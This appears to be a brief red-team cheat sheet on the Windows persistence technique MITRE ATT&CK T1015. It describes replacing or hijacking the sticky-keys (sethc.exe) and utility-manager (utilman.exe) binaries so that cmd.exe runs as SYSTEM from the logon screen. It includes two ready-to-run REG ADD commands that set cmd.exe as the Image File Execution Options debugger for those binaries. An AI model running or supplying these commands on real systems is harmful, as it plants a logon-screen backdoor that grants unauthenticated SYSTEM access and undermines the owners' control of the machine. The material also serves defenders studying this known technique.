# T1015: Persistence - Accessibility Features

- Replacing binaries that load before logon with cmd.exe or whatever you want
- C:\Windows\System32\sethc.exe (Shift x5)
- C:\Windows\System32\utilman.exe  (Windows + U)
- Will execute with SYSTEM



## Binary Replacement

- XP
- Server 2k3/R2
- Will need to be local admin at least
- Or be able to mount the drive in a linux distro



## Using Debugger

- Set cmd.exe as a debugger to the sethc.exe process
- No need to perform file replacement
- Still needs Local admin or ability to boot into a live USB/Disk

```
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /t REG_SZ /v Debugger /d "C:\windows\system32\cmd.exe" /f

REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe" /t REG_SZ /v Debugger /d “C:\windows\system32\cmd.exe” /f
```



### MITRE ATT&CK

<https://attack.mitre.org/techniques/T1015/>